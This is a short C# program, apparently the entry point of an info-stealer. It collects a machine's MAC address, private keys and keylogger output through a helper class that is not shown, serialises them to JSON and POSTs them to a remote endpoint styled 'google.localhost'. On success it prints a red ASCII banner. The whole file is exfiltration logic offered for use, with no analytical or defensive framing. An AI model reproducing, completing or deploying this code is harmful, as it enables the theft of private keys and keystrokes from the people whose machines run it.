using Domain;
using UserDataServicesLocal;

namespace ProjectRoot
{
    internal static class Program
    {
        private static readonly HttpClient httpClient = new();
        private static readonly UserDataServices userDataServices = new();

        [STAThread]
        static async Task Main()
        {
            var userData = new UserData();

            userData.MacAddress = userDataServices.GetMacAddress();
            userData.PrivateKeys = userDataServices.GetPrivateKeys();
            userData.Keyloggers = userDataServices.GetKeyloggers();

            // Envoyer les données via POST
            await SendUserData(userData);
        }

        private static async Task SendUserData(UserData userData)
        {
            var json = Newtonsoft.Json.JsonConvert.SerializeObject(userData);
            var content = new StringContent(json, System.Text.Encoding.UTF8, "application/json");

            var response = await httpClient.PostAsync("https://google.localhost/api/v1/UserData", content);

            if (response.IsSuccessStatusCode)
            {
                Console.ForegroundColor = ConsoleColor.Red;
                Console.WriteLine(@"
███████╗ ██████╗  ██████╗ 
██╔════╝██╔═══██╗██╔════╝ 
███████╗██║   ██║██║  ███╗
╚════██║██║   ██║██║   ██║
███████║╚██████╔╝╚██████╔╝
╚══════╝ ╚═════╝  ╚═════╝ 
        ");
                Console.ResetColor();
            }
            else
            {
                Console.WriteLine($"Failed to send data. Status code: {response.StatusCode}");
            }
        }
    }
}
